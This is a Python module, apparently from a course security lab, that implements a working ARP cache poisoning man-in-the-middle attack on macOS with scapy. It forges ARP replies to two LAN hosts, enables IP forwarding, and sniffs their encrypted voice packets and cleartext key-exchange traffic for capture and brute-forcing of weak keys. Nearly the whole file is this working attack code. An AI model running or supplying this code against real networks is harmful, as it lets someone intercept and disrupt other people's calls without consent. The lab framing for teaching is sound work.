"""
REAL layer-2 man-in-the-middle via ARP cache poisoning (macOS).

This is NOT a simulation: it sends forged ARP replies on the wire so two real
devices on the same LAN send their traffic to THIS machine, enables IP
forwarding so the call keeps flowing (transparent on-path relay), and sniffs
the redirected packets. Use ONLY on a network and devices you own/control --
this is for the course's own lab.

Requirements (all enforced at runtime, never at import):
  - the `scapy` package installed, and
  - running as root (raw ARP send + BPF sniff + sysctl need it):
        sudo .venv/bin/python main.py

What this gives you and what it does NOT:
  - Forwarding redirected packets puts you ON the path, so you can CAPTURE the
    encrypted audio, TERMINATE the call, and brute-force a WEAK key from the
    captured packets -> real audio.
  - It does NOT by itself decrypt a STRONG-key call: A and B still run their
    RSA key exchange end to end, so on-path forwarding only sees ciphertext.
    Live decryption of a strong key needs the active transparent-proxy stage
    (ARP + pf redirect + per-leg key exchange), not just forwarding.

Everything here imports scapy lazily inside functions, so importing this module
(and therefore launching the app) never fails when scapy is absent.
"""

import os
import re
import subprocess
import threading


def available() -> bool:
    """True if scapy can be imported (the real attack can run)."""
    try:
        import scapy  # noqa: F401
        return True
    except Exception:
        return False


def is_root() -> bool:
    """True if we have the privileges raw ARP / BPF / sysctl need."""
    try:
        return os.geteuid() == 0
    except AttributeError:
        return False


def readiness() -> str:
    """A short human string describing whether the real attack can run."""
    if not available():
        return "scapy not installed — pip install scapy"
    if not is_root():
        return "needs root — relaunch with: sudo .venv/bin/python main.py"
    return "ready"


def _ip_forwarding(on: bool) -> None:
    subprocess.run(["sysctl", "-w", f"net.inet.ip.forwarding={1 if on else 0}"],
                   check=False, capture_output=True)


def _ip_forwarding_state() -> bool:
    out = subprocess.run(["sysctl", "-n", "net.inet.ip.forwarding"],
                         check=False, capture_output=True, text=True)
    return out.stdout.strip() == "1"


def _configure_scapy() -> None:
    """macOS refuses promiscuous mode; we don't need it (after poisoning, the
    victims unicast their frames to us), so turn it off to avoid
    'Cannot set promiscuous mode on interface'."""
    try:
        from scapy.all import conf
        conf.sniff_promisc = 0
        conf.promisc = 0
    except Exception:
        pass


def _norm_mac(mac: str) -> str:
    # macOS prints MACs with leading zeros stripped (1:2:...); pad to 2 hex digits
    try:
        return ":".join(f"{int(o, 16):02x}" for o in mac.split(":"))
    except ValueError:
        return mac


def _mac_from_arp_table(ip: str):
    out = subprocess.run(["arp", "-n", ip], check=False,
                         capture_output=True, text=True).stdout
    m = re.search(r"([0-9a-fA-F]{1,2}(?::[0-9a-fA-F]{1,2}){5})", out)
    return _norm_mac(m.group(1)) if m else None


def default_interface():
    """The interface for the default route (what we poison/sniff on)."""
    out = subprocess.run(["route", "-n", "get", "default"], check=False,
                         capture_output=True, text=True).stdout
    for line in out.splitlines():
        line = line.strip()
        if line.startswith("interface:"):
            return line.split(":", 1)[1].strip()
    return None


def resolve_mac(ip: str):
    """Resolve a LAN IP to a MAC via the OS ARP table only — no scapy, so macOS
    never complains about promiscuous mode. Prime the cache with a ping and read
    `arp`, retrying a few times in case the reply is slightly delayed."""
    for _ in range(4):
        subprocess.run(["ping", "-c", "1", "-t", "1", ip],
                       check=False, capture_output=True)
        mac = _mac_from_arp_table(ip)
        if mac and mac != "ff:ff:ff:ff:ff:ff":
            return mac
    return None


class ArpMitm:
    """Poison two victims so their traffic flows through us; optionally sniff it.

    on_log(str)         progress/status callback.
    on_packet(bytes)    called with each sniffed UDP payload (the raw voice
                        packet: 4-byte header + ciphertext), for capture/brute
                        force.
    on_control(bytes)   called with each sniffed TCP payload (the control
                        channel: handshake + key exchange, in the clear), so
                        the caller can read the algorithm + salt the call uses.
                        Omit both to forward only (no sniff).
    """

    def __init__(self, victim_a_ip, victim_b_ip, on_log=None, on_packet=None,
                 on_control=None):
        self.a_ip = victim_a_ip
        self.b_ip = victim_b_ip
        self.on_log = on_log or (lambda _m: None)
        self.on_packet = on_packet
        self.on_control = on_control
        self.a_mac = None
        self.b_mac = None
        self.iface = None
        self._stop = threading.Event()
        self._threads = []
        self._prev_forwarding = None

    # -------------------------------------------------------------- lifecycle
    def start(self):
        if not available():
            raise RuntimeError("scapy not installed")
        if not is_root():
            raise RuntimeError("must run as root (sudo)")
        _configure_scapy()
        self.iface = default_interface()

        self.a_mac = resolve_mac(self.a_ip)
        self.b_mac = resolve_mac(self.b_ip)
        if not self.a_mac or not self.b_mac:
            raise RuntimeError(f"could not resolve MACs (A={self.a_mac!r}, "
                               f"B={self.b_mac!r}) — are both on this LAN?")

        self._prev_forwarding = _ip_forwarding_state()
        _ip_forwarding(True)
        self.on_log(f"forwarding on · poisoning {self.a_ip} ({self.a_mac}) "
                    f"<-> {self.b_ip} ({self.b_mac})")

        self._stop.clear()
        self._spawn(self._poison_loop)
        if self.on_packet is not None or self.on_control is not None:
            self._spawn(self._sniff_loop)

    def stop(self):
        self._stop.set()
        self._restore_arp()
        if self._prev_forwarding is False:
            _ip_forwarding(False)
        self.on_log("stopped · ARP caches restored, forwarding reset")

    # ----------------------------------------------------------------- worker
    def _spawn(self, target):
        t = threading.Thread(target=target, daemon=True)
        t.start()
        self._threads.append(t)

    def _poison_loop(self):
        from scapy.all import ARP, Ether, sendp
        while not self._stop.is_set():
            # op=2 is an ARP reply ("is-at"). Tell A that B's IP is at OUR MAC
            # and B that A's IP is at OUR MAC. Send at LAYER 2 with an explicit
            # Ethernet dst (the victim's MAC) — an is-at ARP needs it, or scapy
            # can't deliver it to the victim. hwsrc defaults to our own MAC.
            sendp(Ether(dst=self.a_mac) / ARP(op=2, pdst=self.a_ip,
                  hwdst=self.a_mac, psrc=self.b_ip),
                  iface=self.iface, verbose=0)
            sendp(Ether(dst=self.b_mac) / ARP(op=2, pdst=self.b_ip,
                  hwdst=self.b_mac, psrc=self.a_ip),
                  iface=self.iface, verbose=0)
            self._stop.wait(2.0)

    def _sniff_loop(self):
        from scapy.all import sniff
        flt = f"(udp or tcp) and host {self.a_ip} and host {self.b_ip}"
        try:
            # promisc=False: after poisoning, the victims' frames are unicast to
            # us, so we don't need (and macOS won't grant) promiscuous mode.
            sniff(filter=flt, prn=self._on_sniff, store=False, promisc=False,
                  iface=self.iface,
                  stop_filter=lambda _p: self._stop.is_set())
        except Exception as e:
            self.on_log(f"sniff stopped: {e}")

    def _on_sniff(self, pkt):
        try:
            from scapy.all import TCP, UDP
            if UDP in pkt:
                payload = bytes(pkt[UDP].payload)
                if payload and self.on_packet is not None:
                    self.on_packet(payload)
            elif TCP in pkt:
                payload = bytes(pkt[TCP].payload)
                if payload and self.on_control is not None:
                    self.on_control(payload)
        except Exception:
            pass

    def _restore_arp(self):
        # Send the CORRECT mappings a few times so the victims recover quickly.
        if not (self.a_mac and self.b_mac):
            return
        try:
            from scapy.all import ARP, Ether, sendp
            for _ in range(3):
                # restore with the REAL mappings: A relearns B@b_mac, B relearns A@a_mac
                sendp(Ether(dst=self.a_mac) / ARP(op=2, pdst=self.a_ip,
                      hwdst=self.a_mac, psrc=self.b_ip, hwsrc=self.b_mac),
                      iface=self.iface, verbose=0)
                sendp(Ether(dst=self.b_mac) / ARP(op=2, pdst=self.b_ip,
                      hwdst=self.b_mac, psrc=self.a_ip, hwsrc=self.a_mac),
                      iface=self.iface, verbose=0)
        except Exception:
            pass
